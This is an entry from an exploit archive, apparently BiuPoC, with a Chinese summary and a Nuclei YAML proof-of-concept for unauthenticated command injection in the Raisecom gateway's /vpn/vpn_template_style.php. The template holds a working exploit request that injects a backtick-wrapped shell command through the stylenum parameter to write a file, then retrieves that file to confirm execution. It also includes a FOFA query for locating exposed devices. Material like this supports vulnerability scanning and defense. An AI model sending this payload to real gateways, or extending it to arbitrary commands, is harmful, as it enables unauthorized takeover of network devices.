---
title: 'raisecom-rce: Raisecom Gateway vpn_template_style.php - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: raisecom-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/raisecom-rce.yaml
biupoc_url: https://poc.biu.life/ti/wiGpU9PgiJ_A8vvjP5fRk_wePQvsEU15dqlY-ImvhTOLn476Rc1qjy139vX0_IUyVsZGOwwcOk5XiR_ARGhpoZjQX-br5xNHLkZGQa-_ypwpW2M6m-JMT95v0P0bOeYMyg
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/11864
- https://www.sentinelone.com/vulnerability-database/cve-2025-1536/
- https://pentest-tools.com/vulnerabilities-exploits/raisecom-gateway-vpn-template-stylephp-remote-command-execution_27285
- https://www.tenable.com/cve/CVE-2024-7470
- https://github.com/h0e4a0r1t/h0e4a0r1t.github.io/blob/master/2024/sQrromK7x42JbLgY/Command%20Injection%20Vulnerability%20in%20RAISECOM%20Gateway%20Devices-vpn_template_style.php.pdf
- https://www.cvedetails.com/cve/CVE-2024-7470/
- https://nvd.nist.gov/vuln/detail/CVE-2024-7470
- https://github.com/gh-ost00/CVE-2024-7120
- https://vuldb.com/?submit.497021
- https://feedly.com/cve/vendors/raisecom
---

# raisecom-rce: Raisecom Gateway vpn_template_style.php - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wiGpU9PgiJ_A8vvjP5fRk_wePQvsEU15dqlY-ImvhTOLn476Rc1qjy139vX0_IUyVsZGOwwcOk5XiR_ARGhpoZjQX-br5xNHLkZGQa-_ypwpW2M6m-JMT95v0P0bOeYMyg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：raisecom-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The /vpn/vpn_template_style.php endpoint in Raisecom Multi-Service Intelligent Gateway is vulnerable to unauthenticated remote command execution. The stylenum parameter fails to properly sanitize user input, allowing attackers to inject system commands using backticks (`\) or pipe (|`) characters.

## PoC

```yaml
id: raisecom-rce

info:
  name: Raisecom Gateway vpn_template_style.php - Remote Command Execution
  author: 3th1c_yuk1
  severity: critical
  description: |
    The /vpn/vpn_template_style.php endpoint in Raisecom Multi-Service Intelligent Gateway is vulnerable to unauthenticated remote command execution. The stylenum parameter fails to properly sanitize user input, allowing attackers to inject system commands using backticks (`\) or pipe (|`) characters.
  impact: |
    Successful exploitation allows arbitrary command execution on the target device, enabling actions such as file manipulation or system control. This vulnerability affects multiple instances and does not require authentication.
  reference:
    - https://github.com/koishi0x01/CVE/blob/main/CVE_1.md
  metadata:
    verified: true
    max-request: 2
    fofa-query: '"<TITLE>Web user login</TITLE>" && "<META content\==MSHTML 6.00.2900.5583\" name\=GENERATOR></HEAD>"'
  tags: raisecom,rce,intrusive,vuln

variables:
  string: "{{randstr}}"
  filename: "{{to_lower(rand_text_alpha(5))}}"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "Web user login")'
        condition: and
        internal: true

  - raw:
      - |
        GET /vpn/vpn_template_style.php?mySubmit=true&stylenum=%60echo+-e+%27{{string}}%27%3E/www/tmp/{{filename}}.txt%60 HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /tmp/{{filename}}.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200 && status_code_2 == 200"
          - 'contains(content_type_2, "text/plain")'
          - "contains(body_2, '{{string}}')"
        condition: and
# digest: 4b0a00483046022100ae7ce53eb008a7352e22a70a3c2f656173357db9d5d2cca142c3f97503b0f397022100a9484f06c2d63054f0432dc3d3a9bb20bae89bc9e315624c9ba12af6f97c1e2e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_raisecom-rce-raisecom-gateway-vpn-template-style-php-remote-command-execution.yaml`](../../pocs/2025/2025_raisecom-rce-raisecom-gateway-vpn-template-style-php-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/raisecom-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/11864
- https://www.sentinelone.com/vulnerability-database/cve-2025-1536/
- https://pentest-tools.com/vulnerabilities-exploits/raisecom-gateway-vpn-template-stylephp-remote-command-execution_27285
- https://www.tenable.com/cve/CVE-2024-7470
- https://github.com/h0e4a0r1t/h0e4a0r1t.github.io/blob/master/2024/sQrromK7x42JbLgY/Command%20Injection%20Vulnerability%20in%20RAISECOM%20Gateway%20Devices-vpn_template_style.php.pdf
- https://www.cvedetails.com/cve/CVE-2024-7470/
- https://nvd.nist.gov/vuln/detail/CVE-2024-7470
- https://github.com/gh-ost00/CVE-2024-7120
- https://vuldb.com/?submit.497021
- https://feedly.com/cve/vendors/raisecom
